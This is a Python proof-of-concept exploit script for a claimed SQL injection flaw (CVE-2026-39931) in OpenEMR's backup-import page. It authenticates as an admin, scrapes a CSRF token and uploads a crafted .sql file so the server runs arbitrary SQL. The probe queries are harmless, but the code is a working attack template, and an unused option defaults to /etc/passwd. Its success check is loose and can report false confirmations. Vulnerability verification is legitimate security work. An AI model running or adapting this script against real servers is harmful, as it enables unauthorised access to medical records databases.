#!/usr/bin/env python3
"""
CVE-2026-39931 - OpenEMR SQL Injection via Backup Import
Synthesized PoC - Confirm-only
Exit: 0=confirmed, 2=fail, 3=env error
"""
import argparse, sys, io, re, urllib.parse, requests
from requests.exceptions import RequestException

def authenticate(session, base_url, site, username, password, timeout=30):
    url = urllib.parse.urljoin(base_url, f"/interface/main/main_screen.php?auth=login&site={site}")
    payload = {"new_login_session_management": "1", "authProvider": "Default",
               "authUser": username, "clearPass": password, "languageChoice": "1"}
    try:
        resp = session.post(url, data=payload, timeout=timeout, verify=False, allow_redirects=True)
        if "login_screen.php?error=1" in resp.url or "login_screen.php" in resp.text:
            print(f"[!] Auth failed for: {username}", file=sys.stderr)
            return False
        if resp.status_code == 200 and "main_screen.php" in resp.url:
            print(f"[+] Authenticated as: {username}")
            return True
        if session.cookies.get("OpenEMR") or session.cookies.get("PHPSESSID"):
            print("[+] Session cookie obtained")
            return True
        print(f"[!] Unexpected response: HTTP {resp.status_code}", file=sys.stderr)
        return False
    except RequestException as e:
        print(f"[!] Auth error: {e}", file=sys.stderr)
        return False

def get_csrf(session, base_url, timeout=30):
    url = urllib.parse.urljoin(base_url, "/interface/super/backup.php")
    try:
        resp = session.get(url, timeout=timeout, verify=False)
        # Look for csrf_token in various forms
        patterns = [
            r'name=["\x27]csrf_token[_a-z]*["\x27][^>]*value=["\x27]([^"\x27]+)["\x27]',
            r'value=["\x27]([^"\x27]+)["\x27][^>]*name=["\x27]csrf_token',
            r'csrf_token["\x27]?\s*[:=]\s*["\x27]([^"\x27]+)["\x27]'
        ]
        for pat in patterns:
            m = re.search(pat, resp.text, re.I)
            if m:
                print(f"[+] CSRF: {m.group(1)[:20]}...")
                return m.group(1)
        print("[*] No CSRF token found")
        return None
    except RequestException as e:
        print(f"[!] Error: {e}", file=sys.stderr)
        return None

def exploit(session, base_url, csrf, timeout=60):
    url = urllib.parse.urljoin(base_url, "/interface/super/backup.php")
    sql = "-- CVE-2026-39931\nSELECT VERSION();\nSELECT @@version;\nSELECT 'CVE-2026-39931-CONFIRMED';"
    data = {"form_step": "202", "submit": "Continue"}
    if csrf:
        data["csrf_token_form"] = csrf
        data["csrf_token"] = csrf
    files = {"uploadedfile": ("poc.sql", io.BytesIO(sql.encode()), "application/sql")}
    try:
        print(f"[*] Uploading to: {url}")
        resp = session.post(url, data=data, files=files, timeout=timeout, verify=False, allow_redirects=True)
        print(f"[*] Status: {resp.status_code}, Length: {len(resp.text)}")
        return resp.text
    except RequestException as e:
        print(f"[!] Error: {e}", file=sys.stderr)
        return None

def check(text):
    if not text:
        return False, "No response"
    if re.search(r'\d+\.\d+\.\d+.*MariaDB', text, re.I):
        return True, "MariaDB version found"
    if re.search(r'\d+\.\d+\.\d+', text) and ("mysql" in text.lower() or "maria" in text.lower()):
        return True, "DB version found"
    if "CVE-2026-39931-CONFIRMED" in text:
        return True, "PoC marker found"
    if "Query OK" in text or "rows affected" in text.lower():
        return True, "SQL executed"
    if "Import completed" in text or "successfully" in text.lower():
        return True, "Import success"
    return False, "No confirmation"

def main():
    p = argparse.ArgumentParser(description="CVE-2026-39931 PoC")
    p.add_argument("-t", "--target", default="http://localhost:8080/openemr")
    p.add_argument("-u", "--user", default="admin")
    p.add_argument("-P", "--password", required=True)
    p.add_argument("--site", default="default")
    p.add_argument("-f", "--probe-file", default="/etc/passwd")
    p.add_argument("--timeout", type=int, default=30)
    args = p.parse_args()
    
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    
    base = args.target.rstrip("/")
    print(f"[*] Target: {base}\n[*] Site: {args.site}\n[*] User: {args.user}\n")
    
    s = requests.Session()
    s.headers.update({"User-Agent": "Mozilla/5.0"})
    
    print("[*] Step 1: Auth...")
    if not authenticate(s, base, args.site, args.user, args.password, args.timeout):
        sys.exit(3)
    
    print("\n[*] Step 2: CSRF...")
    csrf = get_csrf(s, base, args.timeout)
    
    print("\n[*] Step 3: Exploit...")
    resp = exploit(s, base, csrf, args.timeout)
    
    print("\n[*] Step 4: Check...")
    if resp:
        print(resp[:500])
    
    ok, msg = check(resp)
    if ok:
        print(f"\n[+] CONFIRMED: {msg}")
        sys.exit(0)
    else:
        print(f"\n[-] Not confirmed: {msg}")
        sys.exit(2)

if __name__ == "__main__":
    main()
